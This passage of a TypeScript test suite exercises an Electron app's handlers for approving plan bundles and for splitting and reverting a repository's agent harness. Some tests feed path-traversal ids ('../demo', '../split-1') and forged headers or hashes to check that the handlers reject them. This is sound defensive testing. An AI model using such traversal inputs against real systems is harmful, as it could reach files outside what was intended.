			"/api/v1/lado/approval-bundles/lado-bundle-1",
		]);
		expect(calls.every((call) => call.init.method === "GET")).toBe(true);
	});

	it("refuses a decided bundle and a superseded plan before the confirmation", async () => {
		const decided = bundleSetup({ bundle: () => json(200, bundleResponse({ state: "superseded", supersededBy: "lado-bundle-2" })) });
		await expect(
			decided.approveBundle({ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-1", stage: 1 }], dropWaits: [] }),
		).resolves.toMatchObject({ code: "LADO_BUNDLE_NOT_PROPOSED" });
		const stale = bundleSetup({ plan2: () => json(200, secondPlan({ latest: false })) });
		await expect(
			stale.approveBundle({ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-2", stage: 2 }], dropWaits: [] }),
		).resolves.toMatchObject({ code: "LADO_PLAN_SUPERSEDED", details: { revisionId: "lado-plan-2", taskId: "lado-task-2" } });
		expect(decided.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(stale.dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("sends nothing when the developer cancels", async () => {
		const { approveBundle, calls, dialog } = bundleSetup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(
			approveBundle({ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-2", stage: 2 }], dropWaits: [] }),
		).resolves.toEqual({ status: "cancelled" });
		expect(calls.every((call) => call.init.method === "GET")).toBe(true);
	});

	it("shows each item's waits over the whole bundle and signs the daemon's hashes", async () => {
		const { approveBundle, calls, dialog } = bundleSetup();
		// Only the stage 2 task: it still waits for the after task and the
		// stage 1 task left out. A hash from the renderer is ignored.
		const result = await approveBundle({
			bundleId: "lado-bundle-1",
			items: [{ revisionId: "lado-plan-2", stage: 2, sha256: "f".repeat(64) }],
			dropWaits: [],
		});
		expect(result).toMatchObject({ status: "approved", approval: { approvals: [{ approvalId: "lado-approval-2" }] } });
		const options = dialogOptions(dialog as never);
		expect(options.message).toBe("Approve the plans of this bundle (1)?");
		expect(options.buttons).toEqual(["Cancel", "Approve (1)"]);
		const text = detail(dialog);
		expect(text).toContain("Issues: github:acme/demo\nStage 2 (1): #13 22222222");
		// The stage rule: the after task, and the stage 1 task left out.
		expect(text).toContain("Must merge first (outside the bundle): #9");
		expect(text).toContain("Left out, still waited for: Stage 1 (1): #12");
		expect(text).not.toContain("waits for:");
		expect(text).toContain("Issue changed since the plan: 1 — #13 (back to review at start)");
		expect(text).toContain("replaced earlier proposals of the orchestrator: 1.");
		expect(text).toContain(`Rules sha256 ${POLICY_SHA.slice(0, 12)} (tasks: 1)`);
		const post = calls[calls.length - 1];
		expect(new URL(post.url).pathname).toBe("/api/v1/lado/approval-bundles/lado-bundle-1/approve");
		expectSigned(
			post,
			"POST",
			JSON.stringify({ items: [{ revisionId: "lado-plan-2", sha256: SHA_2, policySha256: POLICY_SHA, stage: 2 }], dropWaits: [] }),
		);
	});

	it("names the waits the developer releases and a moved stage", async () => {
		const { approveBundle, calls, dialog } = bundleSetup();
		await approveBundle({
			bundleId: "lado-bundle-1",
			items: [
				{ revisionId: "lado-plan-1", stage: 1 },
				{ revisionId: "lado-plan-2", stage: 1 },
			],
			dropWaits: ["lado-task-9"],
		});
		const text = detail(dialog);
		expect(text).toContain("Waits you release: #9");
		// Both at stage 1, with the after task released: neither waits.
		expect(text).not.toContain("Must merge first");
		expect(text).not.toContain("Left out");
		expect(text).not.toContain("waits for:");
		expect(text).toContain("Stage 1 (2): #12 aaaaaaaa, #13 22222222");
		expectSigned(
			calls[calls.length - 1],
			"POST",
			JSON.stringify({
				items: [
					{ revisionId: "lado-plan-1", sha256: SHA, policySha256: POLICY_SHA, stage: 1 },
					{ revisionId: "lado-plan-2", sha256: SHA_2, policySha256: POLICY_SHA, stage: 1 },
				],
				dropWaits: ["lado-task-9"],
			}),
		);
	});

	it("passes on the daemon's refusal of the signed approval", async () => {
		const { approveBundle } = bundleSetup({
			approve: () => json(409, { code: "LADO_BUNDLE_WAIT_CYCLE", message: "loop", details: { cycle: ["lado-task-2", "lado-task-9", "lado-task-2"] } }),
		});
		await expect(
			approveBundle({ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-2", stage: 2 }], dropWaits: [] }),
		).resolves.toMatchObject({ status: "error", code: "LADO_BUNDLE_WAIT_CYCLE", details: { cycle: ["lado-task-2", "lado-task-9", "lado-task-2"] } });
	});

	it("names a short issue prefix for each repository of a bundle", async () => {
		const { approveBundle, dialog } = bundleSetup({
			bundle: () => {
				const bundle = bundleResponse();
				return json(200, {
					...bundle,
					after: [{ ...bundle.after[0], issue: "gitlab:git.example.com/shop/back#9" }],
					items: [
						{ ...bundle.items[0], issue: "gitlab:git.example.com/shop/back#12" },
						{ ...bundle.items[1], issue: "gitlab:git.example.com/shop/front#13" },
					],
				});
			},
		});
		await approveBundle({
			bundleId: "lado-bundle-1",
			items: [
				{ revisionId: "lado-plan-1", stage: 1 },
				{ revisionId: "lado-plan-2", stage: 2 },
			],
			dropWaits: [],
		});
		const text = detail(dialog);
		expect(text).toContain("Issues: gitlab:git.example.com/shop/back,\n  gitlab:git.example.com/shop/front\n");
		expect(text).toContain("Stage 1 (1): back#12 aaaaaaaa\nStage 2 (1): front#13 22222222");
		expect(text).toContain("Must merge first (outside the bundle): back#9");
	});

	it("gives an item whose waits the stage rule does not state a line of its own", async () => {
		// The after task is the stage 1 item's own task: it does not wait for
		// itself, which the stage rule alone would not say.
		const { approveBundle, dialog } = bundleSetup({
			bundle: () => json(200, bundleResponse({ after: [{ taskId: "lado-task-1", issue: "github:acme/demo#12", title: "First", state: "planned" }] })),
		});
		await approveBundle({
			bundleId: "lado-bundle-1",
			items: [
				{ revisionId: "lado-plan-1", stage: 1 },
				{ revisionId: "lado-plan-2", stage: 2 },
			],
			dropWaits: [],
		});
		const text = detail(dialog);
		expect(text).toContain("#12 waits for: —");
		expect(text).not.toContain("#13 waits for:");
	});

	// #177: the GTK message box grows with its detail and does not scroll,
	// so 20 items must leave the buttons on screen in every language. A line
	// takes ceil(columns / BUNDLE_LINE_COLUMNS) rows, CJK and Hangul two
	// columns a character.
	describe("the confirmation of 20 items", () => {
		const REPO = "github:LJY981008/agent-orchestrator-fork";
		type ScaleItem = {
			stage: number;
			approve?: boolean;
			risk?: string;
			issueChanged?: boolean;
			rules?: number;
			on?: number;
			ceiling?: LadoCeilingMode;
			blocking?: number;
		};
		type Scale = { items: ScaleItem[]; after: number; dropAfter: number[]; dropItems?: boolean };
		const taskOf = (i: number) => `lado-task-s${i}`;
		const afterOf = (j: number) => `lado-task-a${j}`;
		const shaOf = (i: number) => (0x1000 + i).toString(16).padStart(8, "0").repeat(8);
		const rulesShaOf = (k: number) => (0xabc000 + k).toString(16).padStart(8, "0").repeat(8);
		// Items are #120…#139, after tasks #100…#119.
		const labelOf = (i: number) => `#${120 + i}`;
		const afterLabelOf = (j: number) => `#${100 + j}`;
		const rows = (text: string) =>
			text.split("\n").reduce((sum, line) => sum + Math.max(1, Math.ceil(displayColumns(line) / BUNDLE_LINE_COLUMNS)), 0);
		const render = (template: string, vars: Record<string, string | number>) =>
			template.replace(/\{\{(\w+)\}\}/g, (match, name: string) => String(vars[name] ?? match));
		// A line that starts with head and the lines continuing it.
		const block = (text: string, head: string) => {
			const lines = text.split("\n");
			const at = lines.findIndex((line) => line.startsWith(head));
			if (at < 0) return "";
			const out = [lines[at]];
			for (let i = at + 1; i < lines.length && lines[i].startsWith("  "); i++) out.push(lines[i]);
			return out.join("\n");
		};
		const labels = (text: string) => (text.match(/#\d+/g) ?? []).sort();

		function scaleSetup(scale: Scale, locale: AppLocale) {
			type Handler = (event: unknown, input?: unknown) => Promise<unknown>;
			const handlers = new Map<string, Handler>();
			const shell = { id: 1 } as unknown as WebContents;
			const items = scale.items.map((item, i) => ({
				position: i,
				stage: item.stage,
				taskId: taskOf(i),
				issue: `${REPO}#${120 + i}`,
				title: `A task title that is long enough to matter ${i}`,
				taskState: "planned",
				revisionId: `lado-plan-s${i}`,
				revisionNumber: 1 + (i % 4),
				sha256: shaOf(i),
				risk: item.risk ?? "low",
				parts: 0,
				issueChanged: item.issueChanged ?? false,
				current: true,
				approvable: true,
			}));
			const after = Array.from({ length: scale.after }, (_, j) => ({ taskId: afterOf(j), issue: `${REPO}#${100 + j}`, title: `After ${j}`, state: "running" }));
			const bundle = bundleResponse({ after, items, supersededCount: 1 });
			const calls: { url: string; init: RequestInit }[] = [];
			const fetch = vi.fn(async (url: string, init: RequestInit) => {
				calls.push({ url, init });
				const parsed = new URL(url);
				const { pathname } = parsed;
				if (pathname === "/api/v1/lado/approval-bundles/lado-bundle-1") return json(200, bundle);
				const plan = /^\/api\/v1\/lado\/plans\/lado-plan-s(\d+)$/.exec(pathname);
				if (plan) {
					const i = Number(plan[1]);
					const base = planResponse();
					return json(200, {
						...base,
						revision: { ...base.revision, id: `lado-plan-s${i}`, sha256: shaOf(i), taskId: taskOf(i) },
						task: { ...base.task, id: taskOf(i) },
					});
				}
				if (pathname === "/api/v1/lado/effective") {
					const taskId = parsed.searchParams.get("taskId") ?? "";
					const item = scale.items[Number(taskId.replace("lado-task-s", ""))];
					const on = item.on ?? 12;
					return json(
						200,
						effectiveResponse({
							taskId,
							snapshotSha256: rulesShaOf(item.rules ?? 0),
							permissionCeiling: item.ceiling ?? "bypass-permissions",
							rules: Array.from({ length: on }, (_, k) => effectiveRule(`rule.${k}`, true)),
							problems: Array.from({ length: item.blocking ?? 0 }, () => ({ code: "LADO_RULES_CONFLICT", severity: "blocking", rules: [], details: {} })),
						}),
					);
				}
				if (pathname === "/api/v1/lado/approval-bundles/lado-bundle-1/approve") {
					return json(200, { bundle: { ...bundle, state: "approved" }, approvals: [] });
				}
				return json(404, { code: "NOT_FOUND", message: pathname });
			});
			const dialog = { showMessageBox: vi.fn(async (..._args: unknown[]) => ({ response: 1, checkboxChecked: false })) };
			registerLadoPresenceIpc({
				ipcMain: { handle: (channel: string, handler: Handler) => handlers.set(channel, handler) } as unknown as LadoPresenceDeps["ipcMain"],
				dialog: dialog as unknown as LadoPresenceDeps["dialog"],
				fetch,
				token: () => "desktop-token",
				daemonBaseUrl: () => BASE,
				parentWindow: () => null,
				locale: () => locale,
				isTrustedSender: (sender) => sender === shell,
				now: () => 1_792_399_940_000,
				randomBytes: (size) => new Uint8Array(size),
			});
			const handler = handlers.get(LADO_PRESENCE_APPROVE_BUNDLE_CHANNEL);
			if (!handler) throw new Error("the bundle channel is not registered");
			const approved = scale.items.flatMap((item, i) => (item.approve === false ? [] : [i]));
			const dropWaits = [...scale.dropAfter.map(afterOf), ...(scale.dropItems ? scale.items.map((_, i) => taskOf(i)) : [])];
			const request = {
				bundleId: "lado-bundle-1",
				items: approved.map((i) => ({ revisionId: `lado-plan-s${i}`, stage: scale.items[i].stage })),
				dropWaits,
			};
			return { run: () => handler({ sender: shell }, request) as Promise<LadoPresenceApproveBundleResult>, dialog, calls, approved, dropWaits };
		}

		// Everything the approval signs is in the detail, and every task its
		// rules block.
		async function check(scale: Scale, budget: number) {
			const locales = Object.keys(trayCatalogs) as AppLocale[];
			expect(locales).toHaveLength(10);
			for (const locale of locales) {
				const catalog = trayCatalogs[locale];
				const { run, dialog, calls, approved, dropWaits } = scaleSetup(scale, locale);
				await expect(run()).resolves.toMatchObject({ status: "approved" });
				const text = detail(dialog as never);
				expect(rows(text), `${locale}\n${text}`).toBeLessThanOrEqual(budget);
				const signed = JSON.parse(String(calls[calls.length - 1].init.body)) as { items: { revisionId: string; policySha256: string }[] };
				expect(signed.items).toHaveLength(approved.length);
				// The main snapshot is the hash most items read.
				const counts = new Map<string, number>();
				for (const item of signed.items) counts.set(item.policySha256, (counts.get(item.policySha256) ?? 0) + 1);
				const main = [...counts].sort((a, b) => b[1] - a[1])[0][0];
				expect(text, locale).toContain(`sha256 ${main.slice(0, 12)}`);
				const stages = new Map<number, number[]>();
				for (const i of approved) {
					const one = signed.items.find((item) => item.revisionId === `lado-plan-s${i}`);
					const policy = one?.policySha256 ?? "";
					const fragment = `${labelOf(i)} ${shaOf(i).slice(0, 8)}` + (policy === main ? "" : `/${policy.slice(0, 8)}`);
					expect(text, `${locale} ${fragment}`).toContain(fragment);
					stages.set(scale.items[i].stage, [...(stages.get(scale.items[i].stage) ?? []), i]);
				}
				// Each item under its own stage.
				for (const [stage, items] of stages) {
					const want = items.map(labelOf).sort();
					if (stages.size <= 8) {
						const head = render(catalog["lado.presence.bundle.stage"], { stage, count: items.length, items: "" });
						expect(labels(block(text, head)), `${locale} stage ${stage}`).toEqual(want);
					} else {
						const fragments = items.map((i) => `${labelOf(i)} ${shaOf(i).slice(0, 8)}`).join(", ");
						expect(text, `${locale} stage ${stage}`).toContain(render(catalog["lado.presence.bundle.stagePacked"], { stage, items: fragments }));
					}
				}
				if (dropWaits.length > 0) {
					const head = render(catalog["lado.presence.bundle.released"], { tasks: "" });
					const want = dropWaits.map((task) => (task.startsWith("lado-task-a") ? afterLabelOf(Number(task.slice(11))) : labelOf(Number(task.slice(11))))).sort();
					expect(labels(block(text, head)), locale).toEqual(want);
				}
				const blocked = approved.filter((i) => (scale.items[i].blocking ?? 0) > 0);
				if (blocked.length > 0) {
					const lines = block(text, render(catalog["lado.presence.bundle.rulesBlocking"], { items: "" }));
					for (const i of blocked) expect(lines, locale).toContain(`${labelOf(i)} (${scale.items[i].blocking})`);
					expect(labels(lines), locale).toEqual(blocked.map(labelOf).sort());
				}
			}
		}

		it("keeps 20 items in 3 stages within 32 rows", async () => {
			const risks = ["high", "medium", "low", "high", "medium", "low", "", "medium", "high", "low", "medium", "low", "high", "medium", "low", "", "medium", "low", "high", "low"];
			const items: ScaleItem[] = Array.from({ length: 20 }, (_, i) => ({
				stage: i < 7 ? 1 : i < 14 ? 2 : 3,
				approve: i !== 3 && i !== 9,
				risk: risks[i],
				issueChanged: [1, 5, 11, 15, 18].includes(i),
				blocking: i === 0 || i === 16 ? 2 : 0,
			}));
			await check({ items, after: 3, dropAfter: [1] }, 32);
		});

		it("keeps 20 items in 20 stages within 32 rows", async () => {
			const items: ScaleItem[] = Array.from({ length: 20 }, (_, i) => ({ stage: i + 1, risk: i % 3 === 0 ? "high" : "low" }));
			await check({ items, after: 2, dropAfter: [] }, 32);
		});

		it("keeps the worst bundle within 44 rows: 20 rules snapshots, every one blocking, and 40 released waits", async () => {
			const modes: LadoCeilingMode[] = ["accept-edits", "auto", "bypass-permissions"];
			const items: ScaleItem[] = Array.from({ length: 20 }, (_, i) => ({
				stage: i < 7 ? 1 : i < 14 ? 2 : 3,
				risk: i % 4 === 0 ? "high" : i % 4 === 1 ? "medium" : "low",
				issueChanged: i % 4 === 2,
				rules: i,
				on: 3 + i,
				ceiling: modes[i % 3],
				blocking: 1 + (i % 3),
			}));
			await check({ items, after: 20, dropAfter: Array.from({ length: 20 }, (_, j) => j), dropItems: true }, 44);
		});
	});
});

// LADO fork: splitting a project's repository harness and putting it back
// (#119). The daemon's routes come from the plan's API contract.
describe("splitting a repository harness", () => {
	const splitsPath = "/api/v1/lado/projects/demo/setup/repo-splits";
	const entries: LadoPresenceRepoSplitEntry[] = [
		{ tool: "claude-code", kind: "instructions", name: "CLAUDE.md", action: "move", instructionTarget: "worker" },
		{ tool: "claude-code", kind: "agent", name: "reviewer", action: "move" },
		{ tool: "claude-code", kind: "mcp_server", name: "docs", action: "move" },
		{ tool: "claude-code", kind: "skill", name: "domain", action: "keep" },
	];
	const previewBody = JSON.stringify({ entries, dryRun: true });
	const splitBody = JSON.stringify({ entries, planSha256: PLAN_SHA });

	function dryRun(overrides: Record<string, unknown> = {}) {
		return {
			planSha256: PLAN_SHA,
			os: "linux",
			osVerified: true,
			ladoMode: true,
			repositoryConnected: true,
			items: 2,
			instructions: [{ repoPath: "CLAUDE.md", instructionTarget: "worker" }],
			connectors: [{ name: "docs", key: "docs" }],
			kept: 1,
			deletePaths: [".claude/agents/reviewer.md", "CLAUDE.md"],
			editKeys: [{ path: ".mcp.json", key: "mcpServers.docs" }],
			warnings: [],
			conflicts: [],
			pending: false,
			...overrides,
		};
	}

	function splitView(overrides: Partial<LadoPresenceRepoSplit> = {}): LadoPresenceRepoSplit {
		return { id: "split-1", projectId: "demo", state: "pending_merge", createdAt: "2026-12-16T00:00:00Z", entries: [], ...overrides };
	}

	function harness(routes: { preview?: () => Response; split?: () => Response; revertPreview?: () => Response; revert?: () => Response } = {}) {
		type Handler = (event: unknown, input?: unknown) => Promise<unknown>;
		const handlers = new Map<string, Handler>();
		const shell = { id: 1 } as unknown as WebContents;
		const window = { id: 2 } as unknown as BaseWindow;
		const calls: { url: string; init: RequestInit }[] = [];
		const fetch = vi.fn(async (url: string, init: RequestInit) => {
			calls.push({ url, init });
			const { pathname } = new URL(url);
			const isDryRun = typeof init.body === "string" && init.body !== "" && JSON.parse(init.body).dryRun === true;
			if (pathname.endsWith("/revert")) {
				if (isDryRun) {
					return routes.revertPreview
						? routes.revertPreview()
						: json(200, { splitId: "split-1", entries: [revertEntry()], changedCount: 0 });
				}
				return routes.revert ? routes.revert() : json(200, { applied: true, split: splitView({ state: "reverting" }) });
			}
			if (isDryRun) return routes.preview ? routes.preview() : json(200, dryRun());
			return routes.split ? routes.split() : json(200, { applied: true, split: splitView() });
		});
		const dialog = { showMessageBox: vi.fn(async (..._args: unknown[]) => ({ response: 1, checkboxChecked: false })) };
		let locale: AppLocale = "en";
		registerLadoPresenceIpc({
			ipcMain: { handle: (channel: string, handler: Handler) => handlers.set(channel, handler) } as unknown as LadoPresenceDeps["ipcMain"],
			dialog: dialog as unknown as LadoPresenceDeps["dialog"],
			fetch,
			token: () => "desktop-token",
			daemonBaseUrl: () => BASE,
			parentWindow: () => window,
			locale: () => locale,
			isTrustedSender: (sender) => sender === shell,
			now: () => 1_792_399_940_000,
			randomBytes: (size) => new Uint8Array(size),
		});
		const splitHandler = handlers.get(LADO_PRESENCE_SPLIT_REPO_SETUP_CHANNEL);
		const revertHandler = handlers.get(LADO_PRESENCE_REVERT_REPO_SPLIT_CHANNEL);
		if (!splitHandler || !revertHandler) throw new Error("a repository split channel is not registered");
		return {
			split: (input: unknown, sender: unknown = shell) => splitHandler({ sender }, input) as Promise<LadoPresenceSplitRepoSetupResult>,
			revert: (input: unknown, sender: unknown = shell) => revertHandler({ sender }, input) as Promise<LadoPresenceRevertRepoSplitResult>,
			setLocale: (next: AppLocale) => {
				locale = next;
			},
			calls,
			dialog,
			fetch,
			window,
		};
	}

	function revertEntry(overrides: Record<string, unknown> = {}) {
		return {
			target: "item",
			name: "reviewer",
			repoPath: ".claude/agents/reviewer.md",
			key: "",
			originalSha256: "1".repeat(64),
			currentSha256: "1".repeat(64),
			version: 1,
			changed: false,
			secretSuspected: false,
			...overrides,
		};
	}

	it("previews the split itself, names what moves where, then signs that plan", async () => {
		const { split, calls, dialog, window } = harness();
		// The renderer cannot pick the plan, add fields to an entry or add headers.
		const result = await split({
			projectId: "demo",
			entries: entries.map((entry) => ({ ...entry, content: "forged" })),
			planSha256: "f".repeat(64),
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "split", split: splitView() });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["POST", `${BASE}${splitsPath}`],
			["POST", `${BASE}${splitsPath}`],
		]);
		expectUnsigned(calls[0]!, "POST", previewBody);
		expectSigned(calls[1]!, "POST", splitBody);
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Move this repository harness to LADO?",
				detail:
					"Project: demo\nLADO project items: 2\nLeft in the repository: 1\nPaths the cleanup pull request deletes: 2\n" +
					"Keys it removes from repository files: 1\nplan sha256 eeeeeeeeeeee\n\n" +
					"CLAUDE.md → project instructions (workers)\nMCP server docs → project connector docs\n\n" +
					"Nothing turns on yet. LADO creates a cleanup task now and turns the moved items, instructions and connectors on for this " +
					"project's sessions only after its pull request merges. Project instructions reach every agent's sessions, not only Claude Code's or Codex's.",
				buttons: ["Cancel", "Move to LADO"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
	});

	it("names each instructions target, the warnings and connectors past the limit", async () => {
		const connectors = Array.from({ length: 32 }, (_, i) => ({ name: `server-${i}`, key: `server-${i}` }));
		const { split, dialog } = harness({
			preview: () =>
				json(
					200,
					dryRun({
						instructions: [
							{ repoPath: "CLAUDE.md", instructionTarget: "both" },
							{ repoPath: "AGENTS.md", instructionTarget: "orchestrator" },
						],
						connectors,
						warnings: [{ code: "permission_rule_key" }, { code: "head_differs" }],
					}),
				),
		});
		await expect(split({ projectId: "demo", entries })).resolves.toMatchObject({ status: "split" });
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail).toContain("CLAUDE.md → project instructions (workers and orchestrator)\nAGENTS.md → project instructions (orchestrator)");
		expect(detail).toContain("MCP server server-29 → project connector server-29\n…and 2 more connectors");
		expect(detail).not.toContain("server-30");
		expect(detail).toContain("Warnings: 2. Review them in the app before you confirm.");
	});

	it("sends nothing when the human cancels", async () => {
		const { split, calls, dialog } = harness();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(split({ projectId: "demo", entries })).resolves.toEqual({ status: "cancelled" });
		expect(calls).toHaveLength(1);
		expectUnsigned(calls[0]!, "POST", previewBody);
	});

	it("refuses a request the daemon does not take, before asking it anything", async () => {
		const entry = entries[0]!;
		for (const [input, code] of [
			[{ entries }, "LADO_PROJECT_ID_INVALID"],
			[{ projectId: "../demo", entries }, "LADO_PROJECT_ID_INVALID"],
			[{ projectId: "demo" }, "LADO_SETUP_SPLIT_INVALID"],
			[{ projectId: "demo", entries: [] }, "LADO_SETUP_SPLIT_INVALID"],
			[{ projectId: "demo", entries: [{ ...entry, action: "delete" }] }, "LADO_SETUP_SPLIT_INVALID"],
			[{ projectId: "demo", entries: [{ ...entry, tool: "cursor" }] }, "LADO_SETUP_SPLIT_INVALID"],
			[{ projectId: "demo", entries: [{ ...entry, instructionTarget: "everyone" }] }, "LADO_SETUP_SPLIT_INVALID"],
			[{ projectId: "demo", entries: Array.from({ length: 501 }, (_, i) => ({ ...entry, name: `a-${i}` })) }, "LADO_SETUP_SPLIT_INVALID"],
		] as const) {
			const { split, fetch, dialog } = harness();
			await expect(split(input), JSON.stringify(input).slice(0, 80)).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		const { split, fetch } = harness();
		await expect(split({ projectId: "demo", entries }, { id: 9 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(fetch).not.toHaveBeenCalled();
	});

	it("does not ask about a split the daemon would refuse", async () => {
		const notMovable = { code: "LADO_SETUP_SPLIT_NOT_MOVABLE", details: { name: "lint", reason: "repo_relative_path" } };
		for (const [overrides, code, details] of [
			[{ ladoMode: false }, "LADO_MODE_OFF", undefined],
			[{ repositoryConnected: false }, "LADO_REPOSITORY_NOT_CONNECTED", undefined],
			[{ osVerified: false, os: "windows" }, "LADO_SETUP_OS_UNVERIFIED", { os: "windows" }],
			[{ pending: true }, "LADO_SETUP_SPLIT_PENDING", undefined],
			[{ pending: { id: "split-0", state: "pending_merge" } }, "LADO_SETUP_SPLIT_PENDING", undefined],
			[{ conflicts: [notMovable] }, "LADO_SETUP_SPLIT_NOT_MOVABLE", notMovable.details],
			[{ items: 0, instructions: [], connectors: [] }, "LADO_SETUP_SPLIT_INVALID", undefined],
		] as const) {
			const { split, calls, dialog } = harness({ preview: () => json(200, dryRun(overrides)) });
			const result = await split({ projectId: "demo", entries });
			expect(result, code).toMatchObject({ status: "error", code });
			if (details) expect(result, code).toMatchObject({ details });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls).toHaveLength(1);
		}
		// The LADO mode check comes before the others, as the daemon's does.
		const { split } = harness({ preview: () => json(200, dryRun({ ladoMode: false, osVerified: false, pending: true })) });
		await expect(split({ projectId: "demo", entries })).resolves.toMatchObject({ code: "LADO_MODE_OFF" });
	});

	it("passes the daemon's refusal of the preview through", async () => {
		const refusal = { error: "bad", code: "LADO_SETUP_SPLIT_NOT_MOVABLE", message: "not movable", details: { reason: "literal_credentials" } };
		const { split, dialog } = harness({ preview: () => json(400, refusal) });
		await expect(split({ projectId: "demo", entries })).resolves.toEqual({
			status: "error",
			code: "LADO_SETUP_SPLIT_NOT_MOVABLE",
			message: "not movable",
			details: { reason: "literal_credentials" },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("does not ask about a preview it cannot read, and does not take another project's split", async () => {
		for (const body of [
			dryRun({ planSha256: "short" }),
			dryRun({ osVerified: "yes" }),
			dryRun({ instructions: [{ repoPath: "CLAUDE.md", instructionTarget: "all" }] }),
			dryRun({ connectors: [{ name: "docs" }] }),
			dryRun({ items: -1 }),
			dryRun({ deletePaths: 2 }),
		]) {
			const { split, dialog } = harness({ preview: () => json(200, body) });
			await expect(split({ projectId: "demo", entries })).resolves.toMatchObject({ code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		const { split } = harness({ split: () => json(200, { applied: true, split: splitView({ projectId: "other" }) }) });
		await expect(split({ projectId: "demo", entries })).resolves.toMatchObject({ code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
	});

	it("words the confirmation in every language", async () => {
		for (const locale of APP_LOCALES) {
			const { split, revert, dialog, setLocale } = harness({
				preview: () => json(200, dryRun({ warnings: [{}], connectors: Array.from({ length: 31 }, (_, i) => ({ name: `s${i}`, key: `s${i}` })) })),
				revertPreview: () =>
					json(200, {
						splitId: "split-1",
						entries: Array.from({ length: 11 }, (_, i) => revertEntry({ name: `a${i}`, changed: true, currentSha256: "2".repeat(64) })),
						changedCount: 11,
					}),
			});
			setLocale(locale);
			await split({ projectId: "demo", entries });
			await revert({ splitId: "split-1" });
			for (const call of dialog.showMessageBox.mock.calls) {
				const options = call[call.length - 1] as MessageBoxOptions;
				for (const text of [options.message, options.detail ?? "", ...(options.buttons ?? [])]) {
					expect(text, locale).not.toMatch(/{{|}}|lado\.presence\./);
				}
				expect(options.message, locale).toBe(
					trayCatalogs[locale][call === dialog.showMessageBox.mock.calls[0] ? "lado.presence.repoSplitTitle" : "lado.presence.repoSplitRevertTitle"],
				);
			}
		}
	});

	it("previews the revert, names what changed since the move, then signs the split", async () => {
		const changed = revertEntry({
			target: "item",
			name: "model",
			repoPath: ".claude/settings.json",
			key: "model",
			currentSha256: "2".repeat(64),
			version: 2,
			changed: true,
		});
		const { revert, calls, dialog, window } = harness({
			revertPreview: () => json(200, { splitId: "split-1", entries: [revertEntry(), changed], changedCount: 1 }),
		});
		const revertPath = "/api/v1/lado/setup/repo-splits/split-1/revert";
		const result = await revert({ splitId: "split-1", body: "{\"forged\":true}", headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "reverting", split: splitView({ state: "reverting" }) });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["POST", `${BASE}${revertPath}`],
			["POST", `${BASE}${revertPath}`],
		]);
		expectUnsigned(calls[0]!, "POST", JSON.stringify({ dryRun: true }));
		expectSigned(calls[1]!, "POST", "{}");
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				message: "Put this harness back in the repository?",
				detail:
					"Entries to put back: 2\nChanged in LADO since the move: 1\nsplit split-1\n\n" +
					".claude/settings.json (model): sha256 111111111111 → 222222222222\n\n" +
					"LADO creates a task whose pull request writes these entries back into the repository, changed ones as they are now. " +
					"When it merges, LADO removes the moved items, the instructions block and the connectors; until then they stay on.",
				buttons: ["Cancel", "Put back"],
			}),
		);
	});

	it("does not ask about a revert whose changed content looks like a secret", async () => {
		const secret = revertEntry({ target: "item", name: "env", repoPath: ".claude/settings.json", key: "env", changed: true, secretSuspected: true });
		const { revert, calls, dialog } = harness({
			revertPreview: () => json(200, { splitId: "split-1", entries: [revertEntry(), secret], changedCount: 1 }),
		});
		await expect(revert({ splitId: "split-1" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_SETUP_SPLIT_REVERT_SECRET",
			details: { entries: [{ target: "item", name: "env", repoPath: ".claude/settings.json", key: "env" }] },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls).toHaveLength(1);
	});

	it("refuses an invalid split id, an untrusted sender, a cancel and an answer it cannot read", async () => {
		for (const input of [null, {}, { splitId: 7 }, { splitId: "" }, { splitId: "../split-1" }, { splitId: "x".repeat(129) }]) {
			const { revert, fetch } = harness();
			await expect(revert(input), JSON.stringify(input)).resolves.toMatchObject({ code: "LADO_SETUP_SPLIT_ID_INVALID" });
			expect(fetch).not.toHaveBeenCalled();
		}
		const untrusted = harness();
		await expect(untrusted.revert({ splitId: "split-1" }, { id: 9 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(untrusted.fetch).not.toHaveBeenCalled();

		const cancelled = harness();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.revert({ splitId: "split-1" })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls).toHaveLength(1);

		for (const body of [{ splitId: "split-2", entries: [] }, { splitId: "split-1", entries: [revertEntry({ changed: "yes" })] }]) {
			const { revert, dialog } = harness({ revertPreview: () => json(200, body) });
			await expect(revert({ splitId: "split-1" })).resolves.toMatchObject({ code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
